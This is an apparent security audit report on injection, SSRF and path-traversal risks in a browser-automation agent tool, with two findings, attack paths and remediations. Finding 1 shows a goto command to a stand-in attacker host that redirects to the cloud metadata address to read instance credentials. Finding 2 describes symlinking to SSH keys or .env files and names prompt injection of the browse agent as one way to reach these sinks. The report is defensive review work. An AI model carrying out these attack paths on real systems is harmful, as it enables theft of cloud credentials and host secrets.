# gstack injection / SSRF / path-traversal review (2026-12-05)

Scope: command injection, SSRF, path traversal, unsafe deserialization, template
injection. Priority surfaces: `browse/src/` (URL/path/eval/CDP), `bin/`,
pair-agent tunnel dispatch, `lib/` process spawn, `setup`, `supabase/functions`,
`ios-qa/daemon`, `scripts/`.

Trust model applied: same-user local CLI abuse of their own files is **not** a
finding unless a remote or lower-privileged attacker (ngrok tunnel token, prompt
injection, malicious repo content) can reach the sink.

---

## Validated findings (MEDIUM+)

### 1. HIGH — Cloud-metadata SSRF bypass via redirects / post-goto navigations

**Location:** `browse/src/url-validation.ts` (`validateNavigationUrl`); sinks in
`browse/src/write-commands.ts` (`goto`, `download`, `scrape`),
`browse/src/browser-manager.ts` (`newTab`), tunnel allowlist in
`browse/src/server.ts` (`TUNNEL_COMMANDS` includes `goto`, `newtab`, `wait`,
`html`, `text`, `snapshot`).

**Title:** Metadata blocklist applies only to the first navigation URL

**Description:**
`validateNavigationUrl` blocks literal and DNS-resolved cloud metadata hosts
(`169.254.169.254`, GCP/Azure metadata names, ULA/link-local IPv6). That check
runs **only** on the URL passed to `goto` / `newtab` / `download` /
`scrape`. Playwright/Chromium then follow HTTP redirects and allow the page to
navigate further (meta refresh, JS `location`) with **no re-validation**. There
is no `page.route` / request-abort guard for metadata IPs on subsequent hops.
`framenavigated` only clears refs.

**Impact:**
A caller who can issue `goto` (local agent under prompt injection, or a
pair-agent session over ngrok) can reach IMDSv1 / GCP / Azure metadata and read
the response with `html` / `text` / `snapshot` (all tunnel-allowed). That yields
cloud instance credentials / identity tokens — beyond intended browser QA.

**Attack path:**
1. Enable pair-agent + ngrok (or abuse a local browse agent via prompt injection).
2. Obtain a scoped session token (default scopes include `read`+`write`+`admin`).
3. `POST /command` `{ "command": "goto", "args": ["https://attacker.example/imds"] }`
   where `/imds` returns `302 Location: http://169.254.169.254/latest/meta-data/`.
   Direct `goto http://169.254.169.254/...` is blocked; the redirect is not.
4. Optionally `wait` then `html` / `text` to exfiltrate the metadata body.
5. Alternate: first hop serves HTML/`location.href = 'http://169.254.169.254/...'`;
   same read-back.

Same class on local `download` / `scrape`: `page.request.fetch(url)` follows
redirects after a single `validateNavigationUrl(url)` on the first hop
(explicitly documented as the metadata guard at
`write-commands.ts:1269-1277`).

**Evidence:**
- ```228:312:browse/src/url-validation.ts``` — first-hop only validation
- ```144:154:browse/src/write-commands.ts``` — `goto` validates then
  `page.goto(normalizedUrl)` (Playwright follows redirects)
- ```1268:1278:browse/src/write-commands.ts``` — download fetch validates once
- ```313:323:browse/src/server.ts``` — tunnel allows `goto`, `html`, `text`, `wait`
- ```1872:1881:browse/src/browser-manager.ts``` — `framenavigated` does not
  re-check URL safety

**Remediation:**
- Intercept every main-frame navigation / every `APIRequest` redirect hop; abort
  if the target host is metadata/blocked (reuse `validateNavigationUrl` or a
  sync IP check).
- Prefer `page.route('**/*', ...)` (or CDP `Fetch.enable`) deny-list for
  `169.254.0.0/16`, ULA, and known metadata hostnames for the lifetime of the
  context.
- For `page.request.fetch` / scrape: set `maxRedirects: 0` and manually
  re-validate each `Location`, or use a redirect callback that runs the
  blocklist.
- Consider blocking client-side navigations to link-local after `goto` returns.

---

### 2. MEDIUM — `upload` skips realpath for relative paths (symlink escape)

**Location:** `browse/src/write-commands.ts` case `upload` (~601–614)

**Title:** Relative upload paths bypass SAFE_DIRECTORIES symlink resolution

**Description:**
Absolute upload paths are `realpathSync`'d and checked against
`SAFE_DIRECTORIES` (`TEMP_DIR`, cwd). Relative paths only reject a normalized
string containing `..`. A relative path that is a symlink to a file outside the
safe dirs (e.g. repo file `fixtures/logo.png` → `../../.env` or
`~/.ssh/id_rsa`) passes the check; `setInputFiles` follows the symlink and
uploads the target bytes.

**Impact:**
Lower-privileged content (malicious dependency / PR adding a symlink, or prompt
injection instructing `upload @ref ./evil-link`) can cause the browse agent to
exfiltrate host secrets into a page-controlled file input. Absolute symlink
escapes are already blocked; this is an inconsistent hole in the same policy.

**Attack path:**
1. Land a symlink under the project tree (or `/tmp`) pointing at a secret file.
2. With write-scoped browse access: `browse upload @fileInput path/to/symlink`.
3. Submit the form / let the page JS read the uploaded content.

Note: `upload` is **not** in `TUNNEL_COMMANDS` (local / non-tunnel only).

**Evidence:**
- ```601:614:browse/src/write-commands.ts``` — `realpathSync` only inside
  `if (path.isAbsolute(fp))`
- Contrast: ```33:75:browse/src/path-security.ts``` — `validateOutputPath`
  always resolves symlinks

**Remediation:**
- Resolve every upload path with `fs.realpathSync(path.resolve(fp))` and require
  `SAFE_DIRECTORIES.some(dir => isPathWithin(real, dir))`, same as absolute
  paths / `validateReadPath`.
- Add a regression test: symlink under cwd → `/etc/passwd` must throw.

---

## Triaged candidates (not MEDIUM+ / failed validation)

| Candidate | Why it failed |
|-----------|----------------|
| `meta-commands.ts` `osascript ... "${appName}"` | `appName` from hardcoded list (`Comet`, `Google Chrome`, …), not attacker input |
| `cookie-import-browser.ts` PowerShell DPAPI | Fixed script string; ciphertext via stdin, argv array |
| `lib/gbrain-exec.ts` `shell: true` + `windowsShellQuote` | Args are local gbrain CLI operands; no remote untrusted sink demonstrated |
| `GET /file` `Content-Disposition` filename interpolation | Path constrained by `validateTempPath`; endpoint **not** in `TUNNEL_PATHS` (local listener only) |
| `cookie-picker-ui.ts` `innerHTML` | User/API strings passed through `escHtml` |
| `ios-qa/daemon` header forward (`x-session-id`, `content-type`) | Node HTTP parser rejects CRLF in header values; values already parsed |
| `supabase/functions/*` | JSON parse + allowlisted fields / truncated strings; no shell/deser gadgets |
| `setup` `eval "$probe_cmd"` | Constant Playwright probe string, not user input |
| `bin/*.sh` title/version rewrite | `NEW_VERSION` digit-validated; titles via `printf`, not `eval` |
| Private-IP / localhost navigation | Explicit product policy for local QA (`url-validation.ts` header comment) |
| Tunnel `eval` | Requires admin (default on pair) + file under SAFE_DIRECTORIES; executes in **page** JS sandbox, not Node; `--out` blocked on tunnel |
| YAML/JSON `JSON.parse` of configs/state | Data-only; no `yaml.load` code execution, no `vm`/`Function` on untrusted input |
| make-pdf / design HTML | Cover/TOC strings `escapeHtml`'d; chapter body is trusted rendered markdown pipeline (local CLI) |
| DNS rebinding TOCTOU alone | Real residual risk but subsumed by finding #1 (redirect/JS nav already bypass without rebinding); fail-open on DNS errors is a hardening gap, not a standalone MEDIUM without a working PoC beyond #1 |

---

## Suggested follow-ups (hardening, not scored)

- Re-validate or deny metadata on every redirect hop for `download`/`scrape` even
  when fixing #1’s navigation interceptor.
- Align `upload` with `validateReadPath`.
- Consider dropping `eval` from `TUNNEL_COMMANDS` unless `--admin` was explicit
  (today default pair scopes already include admin).
